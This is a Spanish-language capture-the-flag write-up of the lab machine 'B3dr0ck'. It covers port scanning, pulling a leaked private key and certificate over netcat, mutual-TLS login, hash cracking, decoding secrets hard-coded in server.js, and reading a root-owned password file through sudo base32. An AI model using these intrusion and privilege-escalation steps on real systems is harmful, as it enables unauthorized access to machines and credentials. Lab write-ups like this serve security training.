### 1. Enumeración

#### Escaneo de puertos

Iniciamos un escaneo de puertos para enumerar los puertos abiertos, descubrir servicios expuestos e identificar posibles vectores de ataque.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d.png" style="max-width:100%; border-radius:8px;">

El reconocimiento inicial con **Scapot** reveló tres puertos abiertos: `80/HTTP`, `22/SSH` y `4040`. Para enumerarlos en profundidad ejecutamos los scripts NSE de Nmap.

```
PORT     STATE SERVICE      VERSION
22/tcp   open  ssh          OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http         nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to https://10.66.173.4:4040/
4040/tcp open  ssl/yo-main?
| ssl-cert: Subject: commonName=localhost
```

El servicio HTTP del puerto 4040 expone una página de "ABC — Abbadabba Broadcasting Company" que filtra notas internas de un usuario llamado *Barney*:

```
Hey, it's Barney. I only figured out nginx so far, what the h3ll is a database?!?
Bamm Bamm tried to setup a sql database, but I don't see it running.
Looks like it started something else, but I'm not sure how to turn it off...
said it was from the toilet and OVER 9000!
```

#### Enumeración web

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d2.png" style="max-width:100%; border-radius:8px;">

La aplicación web revela datos valiosos de reconocimiento. Indica que el sistema está en desarrollo y expone notas internas de Barney. Deducimos que el servidor corre **Nginx**, mientras que una base de datos SQL no se configuró correctamente. La referencia a "OVER 9000" sugiere un puerto de numeración alta en uso.

A partir de esto, realizamos un escaneo dirigido al rango 9000–65535, que reveló los puertos `9009` y `54321` abiertos.

```
sudo nmap -Pn -n -p9000-65535 -sV --min-rate 5000 -sS 10.66.173.4 -vvv

PORT      STATE SERVICE     VERSION
9009/tcp  open  pichat?
54321/tcp open  ssl/unknown
```

### 2. Explotación

Al interactuar con el servicio del puerto `9009` descubrimos que funciona como un mecanismo inseguro de recuperación de certificados. Al enviar palabras clave como `key` o `certificates`, el servicio divulga la **clave privada RSA** y el **certificado de cliente** correspondientes, sin ninguna autenticación.

```
nc 10.66.173.4 9009

What are you looking for? key
Sounds like you forgot your private key. Let's find it for you...
-----BEGIN RSA PRIVATE KEY-----
... (clave privada divulgada) ...
-----END RSA PRIVATE KEY-----
```

```
What are you looking for? certificates
Sounds like you forgot your certificate. Let's find it for you...
-----BEGIN CERTIFICATE-----
... (certificado de cliente de "Barney Rubble" divulgado) ...
-----END CERTIFICATE-----
```

Poder obtener tanto el certificado como su clave privada compromete cualquier servicio que dependa de ese modelo de confianza, permitiendo un bypass total de autenticación.

Usando el certificado y la clave privada obtenidos, realizamos autenticación TLS mutua contra el servicio del puerto `54321`:

```
openssl s_client -connect 10.66.173.4:54321 -cert certificate -key client.key
```

Esto nos da acceso a una interfaz interactiva restringida (`b3dr0ck>`). El comando `help` divulga una pista de contraseña en forma de hash MD5 asociado al usuario **Barney Rubble**:

```
d1ad7c0a3805955a35eb260dab4180dd
```

Al crackear el hash obtenemos la contraseña de Barney, que usamos para conseguir una shell como **barney**.

### 3. Post-explotación

#### Movimiento lateral a fred

Tras obtener una shell como **barney**, un `sudo -l` muestra que el usuario puede ejecutar `/usr/bin/certutil` como root:

```
(ALL : ALL) /usr/bin/certutil
```

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d3.png" style="max-width:100%; border-radius:8px;">

El análisis del binario `certutil` revela que intenta leer un archivo protegido. Como usuario sin privilegios falla (`EACCES`), pero al poder ejecutarse con `sudo` sí puede acceder al material criptográfico protegido.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d4.png" style="max-width:100%; border-radius:8px;">

Revisando el código fuente de la aplicación en `/usr/share/abc/dist/server.js` encontramos una función crítica que realiza **doble decodificación Base64**:

```
var dd = function(s){
  return Buffer.from(Buffer.from(s,"base64").toString(),"base64").toString()
};
```

Se identifican dos secretos codificados:

```
var FRED_SEC = dd("V1dGaVltRkVZV0ppWVVRd01EQXdJUW89Cg==");
var BARNEY_SEC = dd("WkRGaFpEZGpNR0V6T0RBMU9UVTFZVE0xWldJeU5qQmtZV0kwTVRnd1pHUT0=");
```

Decodificar el valor de Fred nos da su contraseña:

```
echo "V1dGaVltRkVZV0ppWVVRd01EQXdJUW89Cg==" | base64 -d | base64 -d
```

Esto nos da acceso como **fred**.

#### Escalada a root

Ejecutando `sudo -l` como **fred** vemos:

```
User fred may run the following commands on ip-10-66-173-4:
    (ALL : ALL) NOPASSWD: /usr/bin/base32 /root/pass.txt
    (ALL : ALL) NOPASSWD: /usr/bin/base64 /root/pass.txt
```

Ambas utilidades pueden leer el archivo `/root/pass.txt`, propiedad de root. Aprovechándolo, leemos el archivo con `base32`:

```
sudo /usr/bin/base32 /root/pass.txt
```

La salida estaba codificada varias veces. Decodificando secuencialmente (Base32 → Base32 → Base64) recuperamos el valor original:

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d5.png" style="max-width:100%; border-radius:8px;">

El hash recuperado se envió a CrackStation, que reveló la contraseña en texto plano del usuario **root**, permitiendo finalmente el compromiso total del sistema y completando la máquina B3dr0ck.

<img src="/budahacksecurity/uploads/md_images/b3dr0ck/b3d6.png" style="max-width:100%; border-radius:8px;">
